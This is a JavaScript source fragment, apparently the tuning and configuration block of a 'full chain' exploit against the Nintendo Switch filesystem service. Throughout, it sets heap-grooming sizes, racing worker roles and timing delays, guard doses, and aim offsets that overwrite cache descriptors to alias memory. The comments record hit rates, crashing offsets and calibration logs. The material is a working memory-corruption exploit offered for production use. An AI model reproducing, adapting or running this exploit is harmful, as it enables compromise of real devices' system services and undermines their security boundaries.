     * "start" pauses the game before any grooming runs, so the pin, the candidate, the copy
     * waves, discovery and promotion all see one frozen heap, and the pin's placement is
     * protected. "alias-entry" pauses after the alias-entry counters and just before the copy
     * waves: a shorter window that keeps the game's catch-up out of the pre-pin reads, at the
     * price of an unprotected pin.
     */
    var FREEZE_AT = "start";
    /*
     * Draw the log panel on the console screen. Kept for runs where the console screen is the
     * only output: the persistence path has no network, so the panel is the whole record. A run
     * captured on the PC with `--save-logs` reads nothing from it and saves one DOM append per
     * line plus the frame pacing.
     *
     * v3: off. The bench captures every run on the PC, and the panel displaces the loader's own
     * log display with a CivSwitchFS-styled <pre>, which changes how the on-screen log looks.
     * With the overlay off the loader's native display and TCP echo stay untouched and the
     * persistence forwarder still runs, so the PC-side record loses nothing.
     */
    var LOG_VISUAL_OVERLAY = false;
    /*
     * Where the freeze ends. "copy" thaws as soon as the copy waves return, so discovery runs
     * on the live game, the regime of both known promotions. "promotion" would keep the game
     * paused through memory discovery and promotion instead.
     */
    var FREEZE_THAW_AFTER = "copy";
    /*
     * One-line run description, printed once at the top of a verbose log. Kept in sync with the
     * armed knobs: a diagnostic run must say so, and a production run must not carry a
     * bench label.
     */
    var RUN_INTENT = "production: full chain, regime gate drains to band, game threads frozen at each attempt, thaw at copy";
    /*
     * Waves one cache-address step may spend: the cache-metadata-page, cache-address,
     * cache-period and cache-retained-array stages all call installCacheAddressCopy. The field
     * copy has its own budget, MAX_COPY_WAVES_PER_STEP. Five is one wave above the longest
     * observed step; an address step that fails leaves a dirty endpoint, so the extra wave is
     * kept.
     */
    var MAX_ADDRESS_WAVES_PER_STEP = 5;
    /*
     * Waves one field-copy step may spend. Three covers every accepted copy step seen in the
     * low-floor runs; the budget has never needed more.
     */
    var MAX_COPY_WAVES_PER_STEP = 3;
    /*
     * Waves the direct path spends qualifying the pin before the candidate exists.
     * Measured at 2 to 3 per attempt, so five leaves room for one unlucky wave
     * without consuming the whole attempt on pin qualification.
     */
    var MAX_PIN_WAVES = 5;
    /*
     * How many consecutive pin waves may leave the heap counters byte-identical before the pin
     * phase gives up. Two means three waves run: one that sets the reading plus two repeats.
     *
     * A retry is not free: each pin wave writes 7 MiB to the BC save and puts eleven threads in
     * flight. One repeat stays allowed because the counters do not see the window, which is a
     * timing measurement, so an identical vector does not prove an identical outcome.
     */
    var PIN_FROZEN_WAVE_REPEATS = 2;
    /*
     * Where the pin is created. Inside a wave it costs two to four waves of qualification and
     * three gates (`pin-1st`, `pin-window`, `pin-cost`). A sequential open of the same 6960-byte
     * object removed them and the alias stopped landing, 0/4: without the dirty write's commit
     * the pin falls out of the canary window, and the class-13 group release was tested in the
     * wrong order. The wave version is the working arm; the mini wave below is the validated
     * pin phase.
     */
    var DIRECT_PIN_IN_WAVE = true;
    /* The validated pin phase: three workers (commit, canary, release/pin), one wave. */
    var PIN_PHASE = "mini";
    var PIN_SKIP_DIRTY_WRITE = PIN_PHASE === "no-dirty" || PIN_PHASE === "neither";
    var PIN_SKIP_BOTTLENECK = PIN_PHASE === "no-bottleneck" || PIN_PHASE === "neither";
    /*
     * Open groups before pinning and keep them alive through the attempt. Each group consumes
     * RESERVATION_GROUP_COUNT × 0xD0 chunks, conditioning the free list before later wave
     * groups allocate. Zero disables the conditioning experiment.
     */
    var PRE_PIN_GROUPS = 0;
    /*
     * Reservation-group size: how many cmd-1200 objects each wave's group holds before W9
     * releases it. The release is what leaves the free run below the descriptor array, so the
     * group's chunk count is the one knob that directly sizes the run the shot aims into.
     *
     * v3 provenance (fresh write): 59 is the calibrated default both v3 S4 runs inherited, and
     * they measured it — the burst arm charged exactly (c5 fell 0x11C0 per held page) yet the
     * run under the array never moved: B=0/1/2 all short at 0x670 (logs 20261217-025013 and
     * 20261217-030853). The v1 bench (bedrop-port, the source of truth for what worked)
     * measured the same run and shaped it with this knob instead: probe #1 at 39 was negative
     * (MC's run still >= 5, the run-4 aim moved the canary); probe #2 at 19 — a one-page
     * group, 19 × 0xD0 = 0xF70 — landed the hit ("count-19 alias", 24/24 readbacks). The
     * 2026-12-14 MC promotion ran at group=0xf70 (its ATTEMPT STATE lines) and aliased at
     * 0x2670. v3 dropped the knob and inherited 59, so the sweep has been fighting an unshaped
     * run; this restores the measured geometry with the burst sweep unchanged (no ladder:
     * LADDER_CONFIRM_SHORTS stays 6 = BASE_ATTEMPTS).
     *
     * Safety is unchanged by the count: the heap-restore and pre-release gates are
     * count-independent (pre-release measures the pin/clear probe allocation, the group term
     * cancels), the pin wave's verdict is pinFirstWaveQualified rather than the window (both
     * the 0xf70 and 0x2ff0 runs qualified the pin the same way), and the guard dose lands
     * past the array on a one-page run — an over-shrink is a harmless miss, not a cross. The
     * wave completeness check tracks the same figure (wave.mjs reservationExpected). Revert to
     * 59 to restore the v3 default.
     */
    var RESERVATION_GROUP_COUNT = 19;
    var MAX_ADDRESS_CANDIDATES = 5;
    var MAX_POOL_REFINEMENT_READS = 16;
    var MAX_POOL_ANCHOR_CANDIDATES = 4;
    var MAX_METADATA_ANCHOR_CHECKS = 16;
    var MAX_METADATA_PAGE_PROBES = 4;
    var MAX_ROOT_LAYOUT_SCANS = 4;
    var CANARY_LENGTH = 0x5A0;
    var PINNING_ALLOCATION_BYTES = 6960;
    /*
     * The pin's counted cost belongs to the build, not to the heap: it is what the FS reports
     * for one content-storage object. The figure above is a prior, and a wave that measures
     * another one has met a different build. A wave records the first reading as a candidate
     * and adopts it only when a later pin wave reproduces it exactly.
     *
     * `PINNING_COST_LOCKED` says the current figure came from a measurement.
     * `MAX_PLAUSIBLE_PIN_BYTES` keeps a wild reading from teaching anything: a page-backed
     * storage handle is far below a megabyte.
     */
    var PINNING_COST_LOCKED = false;
    var PINNING_COST_CANDIDATE = 0;
    var MAX_PLAUSIBLE_PIN_BYTES = 0x100000;
    var HEAP_JITTER_BYTES = 192;
    /*
     * Read offset for the alias. The cache lookup compares a block-aligned read offset against
     * the entry's key, so the offset has to stay 0x4000-aligned and satisfy
     * (offset >> 14) % 10 === 0; the widened read then returns the block the descriptor already
     * holds, as long as offset + CACHE_READ_SIZE fits the storage.
     */
    var ALIAS_OFFSET = 0x1400000;
    /*
     * How many cache descriptors the alias readback inspects. The content cache holds 10
     * descriptors of 0x90, indexed by (offset >> 14) % 10. The alias offset sits in bucket zero,
     * so ALIAS_OFFSET + slot * CONTROL_SIZE selects descriptor `slot` (T59). The copy's 18-byte
     * prefix rewrites a descriptor's key but keeps the rest, so only a descriptor that already
     * held a block is readable: slots 1 to 9 are primed before the copy, slot 0 keeps the
     * offset-0 block the alias needs.
     *
     * Filling slots 1 to 9 makes the owned cache array look used, so the promotion's array-shape
     * guard accepts that shape next to the empty tail: each written slot reads back as a clean
     * descriptor (clean dirty byte at +0x11, one 0x4000 block at a block-aligned offset). The
     * bootstrap then zeroes the tail, which only leaks those clean blocks.
     *
     * At 1 the verdict can never be `displaced`, so `STOP_ON_DISPLACED_READBACK` is inert: a copy
     * that crossed the array reads back as `original`. The safe shot plan decides from the
     * verdict, so it forces two primed slots, the smallest count that makes a crossing visible
     * (one 0x90 step), at the cost of one extra 0x4000 block.
     */
    var ALIAS_READBACK_SLOTS = shot ? 2 : 1;
    var MARKER_OFFSET = Number.isSafeInteger(shot?.aim) && shot.aim > 0 ? shot.aim : 0x2340;
    /*
     * Marker offset per attempt, indexed by (attempt - 1) % length. Empty keeps MARKER_OFFSET
     * for every attempt.
     *
     * One attempt per candidate offset is the only way to calibrate: a hit needs
     * (marker - d) to be a multiple of the 0x90 descriptor stride within 0x510, and a chunk
     * step is 0x600, which is not a multiple of 0x90. Two aim points therefore sit on
     * different ladders and cannot bracket each other.
     *
     * An aim has to land exactly on the ladder, or clearly outside [d, d + 0x5A0): a header
     * that starts inside the array at a non-multiple of 0x90 rewrites a descriptor field, and
     * an aim 0x20 past a descriptor head writes the block pointer with 0x1400000, so the next
     * read through that entry follows a wild pointer. An aim at 0x2670 crashed the process
     * after cleanup: the zone above the calibrated aim is followed by a dereference.
     *
     * A safe shot carries its own aim, so the schedule is emptied when one is active: the
     * shot's dose already decides the distance.
     */
    var MARKER_OFFSET_SCHEDULE = [];
    /*
     * Byte length of every copy payload. 0 keeps the natural length, which grows by one byte
     * per nul-write step. A multiple of SLOT_SIZE holds the transport geometry constant: the
     * same pieces, the same 0x800 descriptors, whatever the marker. Filler after the terminator
     * is inert because the path copy stops at the NUL, and a short marker would otherwise drop
     * pieces and change the heap around the copy position.
     */
    var PAYLOAD_BYTES = Number.isSafeInteger(shot?.payloadBytes) && shot.payloadBytes > 0
        ? shot.payloadBytes : 0x2000;
    // The calibrated low floor for both gates, in bytes held in the cache.
    var WINDOW_MINIMUM_CACHE_HELD = 0x600;
    var FIELD_MINIMUM_CACHE_HELD = 0x600;
    /*
     * The FS result code a copy-wave trigger must return. Pin waves return 0x2eea02 (FS
     * description 6005) and copy waves return 0x2eec02 (FS description 6006); a copy wave
     * returning the pin code means the rename hit the wrong path set and the cache write missed
     * the target offset (2/158 original attempts carried one; 0/230 aliased attempts did).
     */
    var EXPECTED_COPY_TRIGGER = 0x2eec02;
    /*
     * Normal alias waves rewrite save:/hole/commit_data (7 MiB) and overlap Commit, which is
     * why the snapshot gets extra re-reads after the release.
     */
    var MONITORING_ROUNDS = 4;
    var CACHE_READ_SIZE = 0x200000;  // 2 MiB widened read
    /*
     * Window score sampling. The capture is 2 MiB; scoring every 8-byte value in it would cost
     * a quarter of a million reads, so the score samples the first 256 KiB at 16-byte strides,
     * where the pointer density is highest (1.70% against 0.24% overall).
     */
    var WINDOW_SCORE_BYTES = 0x40000;
    var WINDOW_SCORE_STRIDE = 0x10;
    var CONTROL_SIZE = 0x4000;       // 16 KiB, one cache block
    var ROOT_CAPTURE_SIZE = 0x4D8000;
    var ROOT_CAPTURE_BACK = 0x500000;
    var ROOT_CAPTURE_GAP = 0x28000;
    var ROOT_CAPTURE_CHUNK = 0x28000;
    var ROOT_CAPTURE_CHUNKS = ROOT_CAPTURE_SIZE / ROOT_CAPTURE_CHUNK;
    /*
     * The 18-byte header the copy inserts at MARKER_OFFSET: the entry's logical offset,
     * the range it covers, the data flag, and the NUL that leaves the entry clean. Its
     * shape is fixed: `alias-header.mjs` counts the zero bytes into copy waves and checks
     * that every byte survives path validation.
     */
    var CACHE_ALIAS_PREFIX = [
        0x00, 0x00, 0x40, 0x01, 0x00, 0x00, 0x00, 0x00,
        0x41, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41,
        0x01, 0x00
    ];

    /*
     * Workers share one pinned core and get distinct priorities. Horizon orders
     * runnable workers by priority on that core; the delays spread their starts so
     * several requests can remain inside fsp-srv at once. BC saves allow that
     * overlap; DirectorySaveDataFileSystem does not, because m_accessor_mutex
     * serialises it. Without the spread there is no race to win.
     *
     * Slot 1 is the bottleneck IStorage::Read, and for it the delay is a margin lever,
     * not just a spread entry. The copy-wave gate scores
     * margin = bottleneck.end - tightestGuard.start and requires >= 300 us. A 64 KiB
     * read on MC content storage finishes in roughly 0.3-1.1 ms, so starting it at the
     * old 300 us left it long done before the guard window opened (release at ~1.7 ms
     * plus the guard delays): log 20261217-023658 measured margin -565..-1526 us and
     * the trigger's no-abort sample saw bottleneckFinished already set, so every copy
     * wave was rejected "window not qualified". Holding slot 1 back to 3.2 ms keeps the
     * read in flight across the guard window (margin ~ +1.5..+2.3 ms) and leaves
     * bottleneckFinished clear when the trigger samples it. This is the same lever
     * kayvzXD's bedropFS pulls to keep WAVE_READ_SIZE at 64 KiB.
     */
    var roleDelays = [0, 3200000, 350000, 450000, 550000, 650000, 1000000, 1200000, 1300000, 1700000];
    /*
     * Guard dose: the number of RenameFile requests the wave holds in flight before the
     * trigger. A guard sends one request with two 0x300-byte paths; the module allocates a
     * 0x301 class-42 buffer per path before it takes the directory, so a guard holds two 0x330
     * chunks for the length of its handler. Every extra guard moves the copy buffer by two
     * chunks in the class-42 slab: the free run below the descriptor array is worth 0x1000 per
     * page, and the trigger's buffer lands at
     * (runPages - carvedPages) * 0x1000 - chunkIndex * 0x330 below the array.
     *
     * The list is both the guard order and the priority order: workerRoles is built from it,
     * and the last entry signals the trigger after queueing its own send. Only slots 7, 8, 10
     * and 11 carry a rename packet, and slot 7 belongs to the in-wave candidate read.
     *
     * Two guards is the calibrated production dose and reproduces 0x2340 on a three-page run.
     */
    /*
     * Ascending guard delays for the ladder's rungs, from the production spread outward. The
     * first guard in priority order gets the shortest delay, so a borrowed slot (which sits
     * earlier in `workerRoles`) still sends after the release gate and before the trigger.
     * A tighter spread keeps every guard in flight when the trigger runs: an early completion
     * only under-doses the wave, which the plan turns into a harmless short shot, but the
     * no-abort gate would reject that wave anyway.
     */
    var SHOT_PLAN_GUARD_DELAYS = [100000, 150000, 200000, 250000, 300000, 350000, 400000];
    var GUARD_ROLES = Array.isArray(shot?.guardRoles) && shot.guardRoles.length
        ? shot.guardRoles.slice() : [8, 10, 11];
    var guardDelays = Array.isArray(shot?.guardRoles)
        ? SHOT_PLAN_GUARD_DELAYS.slice(0, GUARD_ROLES.length)
        : [100000, 200000, 300000];
    /*
     * Path slots. `FRAGMENT_ROLES` carries the path pieces, `SPARE_PATH_ROLES` a one-byte
     * descriptor so every launched role still answers the overlap gate, and everything else
     * that is not a guard is left out of the wave. The default list is the four production
     * fragments; a safe shot with a shorter payload frees the tail of it, either as spare
     * roles or as borrowed rename slots.
     */
    var FRAGMENT_ROLES = Array.isArray(shot?.fragmentRoles)
        ? shot.fragmentRoles.slice() : [2, 3, 4, 5];
    /* Path slots launch dynamically: only the roles that carry a real piece. */
    var PATH_SPARE_PHASE = "dynamic";
    /* The class-2 pages this attempt holds through its copy phase; 0 disarms the arm. */
    var CLASS_PAGE_BURST_PAGES = resolveBurstPages(BURST_PAGE_SCHEDULE, attempt);
    var SPARE_PATH_ROLES = [];
    var baselineRoleDelays = roleDelays.slice();
    var baselineGuardDelays = guardDelays.slice();

    var roleLabels = ["commit", "bottleneck", "frag0", "frag1", "frag2", "frag3",
        "canary", "filler0", "filler1", "release", "guard0", "guard1", "trigger"];
    var roleShort = ["C", "B", "F0", "F1", "F2", "F3", "Y", "X0", "X1", "R",
        "G0", "G1", "T"];

    /*
     * The worker roles this wave launches, in priority order. The guards are spliced in ahead
     * of the trigger so each one outranks it and queues its rename first, and behind the
     * release slot because they wait on the gate it raises. Adding or removing a role means
     * editing this list or GUARD_ROLES, because the rest of the pipeline reads them. Slot
     * indices stay stable, so roleLabels[i] always names the same role.
     */
    var workerRoles = [0, 1].concat(FRAGMENT_ROLES)
        .concat(Array.isArray(SPARE_PATH_ROLES) ? SPARE_PATH_ROLES : [])
        .concat([6, 9]).concat(GUARD_ROLES).concat([12]);
    var WORKER_COUNT = workerRoles.length;
    /*
     * The mini pin wave runs only the three roles the pin needs: the commit (0), the canary
     * (6) and the release/pin (9). The trigger (12) is what waits on bottleneckDoneGate and
     * guardLaunchedGate, so dropping it is what lets the bottleneck and the guards go. The
     * copy waves keep the full workerRoles.
     */
    var PIN_WORKER_ROLES = PIN_PHASE === "mini" ? [0, 6, 9] : workerRoles;

    /*
     * Slot for the in-wave candidate read: the first IStorage::Read on the candidate storage,
     * sent from inside the first copy wave instead of S13. It reuses filler slot 7, which
     * already has a packet, a frame, worker resources and a priority position.
     *
     * The slot stays out of workerRoles on purpose: that list drives the pin and warm-up waves
     * too, and the read must not fire there. Only the first copy wave adds it, through
     * helpers/rolesForWave().
     *
     * Off in production. S13 keeps opening the candidate and reading it before the waves,
     * which is the behaviour every calibrated distance was measured against. Turning it on
     * moves the array allocation into the wave, so the calibrated aim no longer applies.
     */
    var CANDIDATE_READ_IN_WAVE = shot ? false : true;
    var CANDIDATE_READ_ROLE = 7;
    /*
     * Sleep between the guard signal and the candidate read. The read has to land after both
     * guards have taken their class 0x330 chunks, so it waits on the same gates as the trigger
     * and only this delay separates the two sends.
     */
    var CANDIDATE_READ_DELAY_NS = 0;
    /* Bytes the in-wave read asks for: the same 16 bytes S13 compares to the control read. */
    var CANDIDATE_READ_BYTES = 16;

    /*
     * The path roles are the labels of the slots that carry a piece or a spare, not the fixed
     * four: a plan that borrows a path slot for the dose must not leave that label in the
     * through list, because the borrowed slot is a guard and its span is read as a guard's.
     */
    var throughRoles = ["commit"].concat(FRAGMENT_ROLES
        .concat(Array.isArray(SPARE_PATH_ROLES) ? SPARE_PATH_ROLES : [])
        .map(function(role) {
            return roleLabels[role];
        }));
    var heldRoles = ["canary"].concat(GUARD_ROLES.map(function(role) {
        return roleLabels[role];
    })).filter(function(name) {
        return workerRoles.indexOf(roleLabels.indexOf(name)) >= 0;
    });

    /*
     * Held roles are the ones the wave needs alive at the copy: the canary and every guard.
     * Deriving the labels from GUARD_ROLES closes the hole for a guard borrowed from a path
     * slot, which a fixed canary-plus-four list would never check.
     */
    var overlapRoles = throughRoles.concat(heldRoles);
    var OVERLAP_COUNT = overlapRoles.length;

    /*
     * Every active role except bottleneck (1), release (9) and trigger (12).
     * Those three have separate lifecycle checks; the remaining workers must
     * signal completion before the wave can pass.
     */
    var protectedRoles = workerRoles.filter(function(role) {
        return role !== 1 && role !== 9 && role !== 12;
    });
    return {
        SLOT_SIZE,
        WAVE_READ_SIZE,
        DIRTY_FILE_SIZE,
        CACHE_BLOCK_BYTES,
        CONDITION_PIPELINE_BLOCKS,
        CONDITION_MAX_BLOCKS_PER_STORAGE,
        CONDITION_READ_OVERHEAD_BLOCKS,
        FREEZE_GAME_THREADS,
        LOG_VISUAL_OVERLAY,
        FREEZE_AT,
        FREEZE_THAW_AFTER,
        RUN_INTENT,
        MAX_ADDRESS_WAVES_PER_STEP,
        MAX_COPY_WAVES_PER_STEP,
        MAX_PIN_WAVES,
        PIN_FROZEN_WAVE_REPEATS,
        DIRECT_PIN_IN_WAVE,
        PIN_PHASE,
        PIN_SKIP_DIRTY_WRITE,
        PIN_SKIP_BOTTLENECK,
        PRE_PIN_GROUPS,
        RESERVATION_GROUP_COUNT,
        MAX_ADDRESS_CANDIDATES,
        MAX_POOL_REFINEMENT_READS,
        MAX_POOL_ANCHOR_CANDIDATES,
        MAX_METADATA_ANCHOR_CHECKS,
        MAX_METADATA_PAGE_PROBES,
        MAX_ROOT_LAYOUT_SCANS,
        CANARY_LENGTH,
        PINNING_ALLOCATION_BYTES,
        PINNING_COST_LOCKED,
        PINNING_COST_CANDIDATE,
        MAX_PLAUSIBLE_PIN_BYTES,
        HEAP_JITTER_BYTES,
        ALIAS_OFFSET,
        ALIAS_READBACK_SLOTS,
        MARKER_OFFSET,
        MARKER_OFFSET_SCHEDULE,
        PAYLOAD_BYTES,
        LADDER_GUARD_COUNT,
        LADDER_MAX_RUN_PAGES,
        LADDER_START_RUNG,
        LADDER_CONFIRM_SHORTS,
        LADDER_HOLD_AFTER_HIT,
        LADDER_STOP_AFTER_HIT,
        HIT_REPLAY_ATTEMPTS,
        BLIND_RESWEEP_ATTEMPTS,
        BURST_PAGE_SCHEDULE,
        CLASS_PAGE_BURST_PAGES,
        REGIME_GATE_ENABLED,
        REGIME_TARGET_C3,
        REGIME_DRAIN_MAX_CYCLES,
        REGIME_DRAIN_FILE_BYTES,
        REGIME_DRAIN_SAVE_GUARD_BYTES,
        REGIME_READFILL_ENABLED,
        REGIME_READFILL_BLOCK_BYTES,
        REGIME_READFILL_POLL_BYTES,
        REGIME_READFILL_MAX_BYTES,
        SHOT_PLAN_GUARD_DELAYS,
        FRAGMENT_ROLES,
        SPARE_PATH_ROLES,
        PATH_SPARE_PHASE,
        STOP_ON_DISPLACED_READBACK,
        WINDOW_MINIMUM_CACHE_HELD,
        FIELD_MINIMUM_CACHE_HELD,
        EXPECTED_COPY_TRIGGER,
        MONITORING_ROUNDS,
        CACHE_READ_SIZE,
        WINDOW_SCORE_BYTES,
        WINDOW_SCORE_STRIDE,
        CONTROL_SIZE,
        ROOT_CAPTURE_SIZE,
        ROOT_CAPTURE_BACK,
        ROOT_CAPTURE_GAP,
        ROOT_CAPTURE_CHUNK,
        ROOT_CAPTURE_CHUNKS,
        CACHE_ALIAS_PREFIX,
        roleDelays,
        GUARD_ROLES,
        guardDelays,
        baselineRoleDelays,
        baselineGuardDelays,
        roleLabels,
        roleShort,
        workerRoles,
        WORKER_COUNT,
        PIN_WORKER_ROLES,
        CANDIDATE_READ_IN_WAVE,
        CANDIDATE_READ_ROLE,
        CANDIDATE_READ_DELAY_NS,
        CANDIDATE_READ_BYTES,
        throughRoles,
        heldRoles,
        overlapRoles,
        OVERLAP_COUNT,
        protectedRoles
    };
}
